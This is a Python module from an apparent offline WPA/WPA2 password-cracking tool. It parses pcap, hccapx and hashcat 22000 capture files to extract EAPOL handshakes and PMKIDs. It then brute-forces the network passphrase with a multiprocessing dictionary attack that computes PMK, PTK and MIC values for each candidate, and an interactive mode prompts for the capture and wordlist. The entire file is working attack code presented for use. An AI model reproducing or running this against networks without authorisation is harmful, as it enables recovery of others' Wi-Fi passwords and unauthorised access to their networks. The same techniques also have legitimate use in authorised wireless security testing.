import os
import struct
import time
from multiprocessing import Pool, cpu_count

from .crypto import compute_pmk, prf_512, compute_mic, check_pmkid
from .utils import PASSWORDS, get_password_variants


# ======================== OFFLINE CRACK WORKER ========================

def _crack_batch(args):
    """Multiprocessing worker: test a batch of passwords against a handshake."""
    passwords, hs = args
    ssid = hs['ssid']
    ap_mac = hs['ap_mac']
    sta_mac = hs['sta_mac']

    if hs['type'] == 'pmkid':
        target = hs['pmkid']
        for pw in passwords:
            pmk = compute_pmk(pw, ssid)
            if check_pmkid(pmk, ap_mac, sta_mac, target):
                return pw
    else:  # eapol
        anonce = hs['anonce']
        snonce = hs['snonce']
        target_mic = hs['mic']
        eapol_frame = hs['eapol_frame']
        key_ver = hs['key_version']
        mac_pair = min(ap_mac, sta_mac) + max(ap_mac, sta_mac)
        nonce_pair = min(anonce, snonce) + max(anonce, snonce)
        for pw in passwords:
            pmk = compute_pmk(pw, ssid)
            ptk = prf_512(pmk, "Pairwise key expansion", mac_pair + nonce_pair)
            kck = ptk[:16]
            mic = compute_mic(kck, eapol_frame, key_ver)
            if mic == target_mic:
                return pw
    return None


# ======================== CAPTURE FILE PARSERS ========================

def parse_eapol_key(data):
    """Parse an EAPOL-Key frame from raw bytes."""
    if len(data) < 99:
        return None
    pkt_type = data[1]
    if pkt_type != 3:  # Not EAPOL-Key
        return None
    pkt_body_len = struct.unpack('>H', data[2:4])[0]
    key_info = struct.unpack('>H', data[5:7])[0]
    nonce = data[17:49]
    mic = data[81:97]
    key_data_len = struct.unpack('>H', data[97:99])[0]

    key_ver = key_info & 0x7
    install = (key_info >> 6) & 1
    key_ack = (key_info >> 7) & 1
    key_mic_flag = (key_info >> 8) & 1

    if key_ack and not key_mic_flag:
        msg_num = 1
    elif key_mic_flag and not key_ack:
        msg_num = 2 if key_data_len > 0 else 4
    elif key_ack and key_mic_flag and install:
        msg_num = 3
    else:
        msg_num = 0

    frame_len = min(4 + pkt_body_len, len(data))
    eapol_zeroed = bytearray(data[:frame_len])
    eapol_zeroed[81:97] = b'\x00' * 16

    return {
        'msg_num': msg_num,
        'key_version': key_ver,
        'nonce': nonce,
        'mic': mic,
        'eapol_frame': bytes(eapol_zeroed),
        'key_data_len': key_data_len,
    }


def parse_pcap(filepath):
    """Parse a .pcap/.cap file and extract WPA handshake(s)."""
    with open(filepath, 'rb') as f:
        data = f.read()
    if len(data) < 24:
        raise ValueError("File too small to be a pcap")

    magic = struct.unpack('<I', data[0:4])[0]
    if magic == 0xa1b2c3d4:
        endian = '<'
    elif magic == 0xd4c3b2a1:
        endian = '>'
    else:
        raise ValueError("Not a valid pcap file")

    link_type = struct.unpack(endian + 'I', data[20:24])[0]

    # Read packets
    offset = 24
    packets = []
    while offset + 16 <= len(data):
        incl_len = struct.unpack(endian + 'I', data[offset + 8:offset + 12])[0]
        if offset + 16 + incl_len > len(data):
            break
        packets.append(data[offset + 16:offset + 16 + incl_len])
        offset += 16 + incl_len

    ssid_map = {}   # bssid (bytes) -> ssid (str)
    eapol_msgs = []  # (sta_mac, ap_mac, key_info_dict)

    for pkt in packets:
        # Strip link-layer header to get 802.11 frame
        if link_type == 127:  # Radiotap
            if len(pkt) < 4:
                continue
            rt_len = struct.unpack('<H', pkt[2:4])[0]
            frame = pkt[rt_len:]
        elif link_type == 105:  # Raw 802.11
            frame = pkt
        elif link_type == 1:  # Ethernet
            if len(pkt) < 14:
                continue
            eth_type = struct.unpack('>H', pkt[12:14])[0]
            if eth_type == 0x888E:
                ki = parse_eapol_key(pkt[14:])
                if ki:
                    if ki['msg_num'] in (1, 3):
                        eapol_msgs.append((pkt[0:6], pkt[6:12], ki))
                    else:
                        eapol_msgs.append((pkt[6:12], pkt[0:6], ki))
            continue
        else:
            continue

        if len(frame) < 24:
            continue
        fc = struct.unpack('<H', frame[0:2])[0]
        ftype = (fc >> 2) & 0x3
        fsub = (fc >> 4) & 0xF
        to_ds = (fc >> 8) & 1
        from_ds = (fc >> 9) & 1

        # Beacon / Probe Response -> extract SSID
        if ftype == 0 and fsub in (5, 8):
            if len(frame) > 36:
                bssid = frame[16:22]
                tagged = frame[36:]
                if len(tagged) >= 2 and tagged[0] == 0:
                    slen = tagged[1]
                    if 0 < slen <= 32 and len(tagged) >= 2 + slen:
                        name = tagged[2:2 + slen].decode('utf-8', errors='replace').strip()
                        if name and bssid not in ssid_map:
                            ssid_map[bssid] = name

        # Data frame -> look for EAPOL
        if ftype == 2:
            addr1, addr2, addr3 = frame[4:10], frame[10:16], frame[16:22]
            if to_ds == 0 and from_ds == 1:
                sta, ap = addr1, addr2
            elif to_ds == 1 and from_ds == 0:
                sta, ap = addr2, addr1
            elif to_ds == 0 and from_ds == 0:
                sta, ap = addr2, addr3
            else:
                continue

            hdr_len = 24
            if to_ds and from_ds:
                hdr_len = 30
            if fsub & 0x8:
                hdr_len += 2

            if len(frame) < hdr_len + 8:
                continue
            llc = frame[hdr_len:hdr_len + 8]
            if llc[0:6] == b'\xaa\xaa\x03\x00\x00\x00':
                if struct.unpack('>H', llc[6:8])[0] == 0x888E:
                    ki = parse_eapol_key(frame[hdr_len + 8:])
                    if ki:
                        eapol_msgs.append((sta, ap, ki))

    # Match handshake pairs (msg1/3 + msg2)
    msg1 = [m for m in eapol_msgs if m[2]['msg_num'] == 1]
    msg2 = [m for m in eapol_msgs if m[2]['msg_num'] == 2]
    msg3 = [m for m in eapol_msgs if m[2]['msg_num'] == 3]

    handshakes = []
    for m2 in msg2:
        sta, ap, ki2 = m2
        anonce = None
        for m in msg1 + msg3:
            if m[1] == ap:
                anonce = m[2]['nonce']
                break
        if anonce is None:
            continue
        ssid = ssid_map.get(ap)
        handshakes.append({
            'type': 'eapol',
            'ssid': ssid,
            'ap_mac': ap,
            'sta_mac': sta,
            'anonce': anonce,
            'snonce': ki2['nonce'],
            'mic': ki2['mic'],
            'eapol_frame': ki2['eapol_frame'],
            'key_version': ki2['key_version'],
        })
    return handshakes


def parse_hccapx(filepath):
    """Parse a .hccapx (hashcat legacy) file."""
    with open(filepath, 'rb') as f:
        data = f.read()
    handshakes = []
    offset = 0
    while offset + 393 <= len(data):
        sig = struct.unpack('<I', data[offset:offset + 4])[0]
        if sig != 0x58504348:  # "HCPX"
            break
        essid_len = data[offset + 9]
        essid = data[offset + 10:offset + 10 + essid_len].decode('utf-8', errors='replace')
        keyver = data[offset + 42]
        keymic = data[offset + 43:offset + 59]
        mac_ap = data[offset + 59:offset + 65]
        nonce_ap = data[offset + 65:offset + 97]
        mac_sta = data[offset + 97:offset + 103]
        nonce_sta = data[offset + 103:offset + 135]
        eapol_len = struct.unpack('<H', data[offset + 135:offset + 137])[0]
        eapol = bytearray(data[offset + 137:offset + 137 + eapol_len])
        eapol[81:97] = b'\x00' * 16

        handshakes.append({
            'type': 'eapol',
            'ssid': essid,
            'ap_mac': mac_ap,
            'sta_mac': mac_sta,
            'anonce': nonce_ap,
            'snonce': nonce_sta,
            'mic': keymic,
            'eapol_frame': bytes(eapol),
            'key_version': keyver,
        })
        offset += 393
    return handshakes


def parse_hc22000(filepath):
    """Parse a .22000/.hc22000 (hashcat modern) file."""
    handshakes = []
    with open(filepath, 'r') as f:
        for line in f:
            line = line.strip()
            if not line or not line.startswith('WPA*'):
                continue
            parts = line.split('*')
            if len(parts) < 8:
                continue
            wpa_type = parts[1]
            mic_or_pmkid = bytes.fromhex(parts[2])
            mac_ap = bytes.fromhex(parts[3])
            mac_sta = bytes.fromhex(parts[4])
            essid = bytes.fromhex(parts[5]).decode('utf-8', errors='replace')

            if wpa_type == '01':  # PMKID
                handshakes.append({
                    'type': 'pmkid',
                    'ssid': essid,
                    'ap_mac': mac_ap,
                    'sta_mac': mac_sta,
                    'pmkid': mic_or_pmkid,
                })
            elif wpa_type == '02':  # EAPOL
                nonce_ap = bytes.fromhex(parts[6])
                eapol_raw = bytearray(bytes.fromhex(parts[7]))
                snonce = bytes(eapol_raw[17:49])
                key_info_val = struct.unpack('>H', eapol_raw[5:7])[0]
                key_ver = key_info_val & 0x7
                eapol_raw[81:97] = b'\x00' * 16
                handshakes.append({
                    'type': 'eapol',
                    'ssid': essid,
                    'ap_mac': mac_ap,
                    'sta_mac': mac_sta,
                    'anonce': nonce_ap,
                    'snonce': snonce,
                    'mic': mic_or_pmkid,
                    'eapol_frame': bytes(eapol_raw),
                    'key_version': key_ver,
                })
    return handshakes


def load_handshake(filepath):
    """Auto-detect capture format and parse handshake(s)."""
    ext = os.path.splitext(filepath)[1].lower()
    if ext in ('.22000', '.hc22000'):
        return parse_hc22000(filepath)
    elif ext == '.hccapx':
        return parse_hccapx(filepath)
    elif ext in ('.pcap', '.cap', '.pcapng'):
        return parse_pcap(filepath)
    else:
        # Try each parser in order
        for parser in (parse_pcap, parse_hccapx, parse_hc22000):
            try:
                result = parser(filepath)
                if result:
                    return result
            except Exception:
                pass
        raise ValueError("Unrecognized capture file format: %s" % filepath)


# ======================== OFFLINE CRACKING ENGINE ========================

def crack_offline(handshake, password_file):
    """Crack a handshake offline using all CPU cores."""
    if not os.path.exists(password_file):
        print("Error: password file not found at %s" % password_file)
        return None

    # Load and deduplicate all password variants
    all_passwords = []
    seen = set()
    with open(password_file, 'r', encoding='utf-8', errors='ignore') as f:
        for line in f:
            pw = line.strip()
            if pw:
                for v in get_password_variants(pw):
                    if v not in seen:
                        seen.add(v)
                        all_passwords.append(v)

    total = len(all_passwords)
    num_workers = max(1, cpu_count())
    batch_size = max(20, total // (num_workers * 20))
    batches = [all_passwords[i:i + batch_size] for i in range(0, total, batch_size)]

    hs_type = handshake['type']
    ssid = handshake['ssid']
    print("\nCracking '%s' (%s) with %d passwords across %d CPU cores..." % (
        ssid, hs_type.upper(), total, num_workers))
    print()

    start = time.time()
    tested = 0
    found = None

    with Pool(processes=num_workers) as pool:
        tasks = [(batch, handshake) for batch in batches]
        for result in pool.imap_unordered(_crack_batch, tasks):
            tested += batch_size
            tested = min(tested, total)
            elapsed = time.time() - start
            rate = tested / elapsed if elapsed > 0 else 0
            remaining = (total - tested) / rate if rate > 0 else 0
            print("\r  [%d/%d] %.0f pw/sec | elapsed: %.1fs | ETA: %.1fs   " % (
                tested, total, rate, elapsed, remaining), end='', flush=True)
            if result is not None:
                found = result
                pool.terminate()
                break

    elapsed = time.time() - start
    print()
    if found:
        print("\n  [SUCCESS] Password: %s" % found)
        print("  Found in %.1f seconds (%d passwords tested)" % (elapsed, tested))
    else:
        print("\n  No match found after %.1f seconds (%d passwords tested)" % (elapsed, total))
    return found


def run_offline():
    """Offline cracking mode: load capture file and crack."""
    print("\n--- Offline Cracking Mode ---\n")
    filepath = input("Path to capture file (.cap/.pcap/.hccapx/.22000): ").strip().strip('"')
    if not os.path.exists(filepath):
        print("File not found: %s" % filepath)
        return

    try:
        handshakes = load_handshake(filepath)
    except Exception as e:
        print("Error parsing file: %s" % e)
        return

    if not handshakes:
        print("No handshakes found in the capture file.")
        return

    # Fill in missing SSIDs
    for hs in handshakes:
        if not hs.get('ssid'):
            ap_hex = hs['ap_mac'].hex()
            hs['ssid'] = input("SSID not found for AP %s. Enter SSID: " % ap_hex).strip()

    print("\nFound %d handshake(s):" % len(handshakes))
    for i, hs in enumerate(handshakes, 1):
        ap_hex = ':'.join('%02x' % b for b in hs['ap_mac'])
        print("  %d) %s  (AP: %s)  [%s]" % (i, hs['ssid'], ap_hex, hs['type'].upper()))

    if len(handshakes) > 1:
        while True:
            choice = input("\nSelect handshake to crack (1-%d): " % len(handshakes)).strip()
            try:
                idx = int(choice) - 1
                if 0 <= idx < len(handshakes):
                    break
            except ValueError:
                pass
            print("Invalid choice.")
    else:
        idx = 0

    pw_file = input("\nPassword file [%s]: " % PASSWORDS).strip() or PASSWORDS
    crack_offline(handshakes[idx], pw_file)
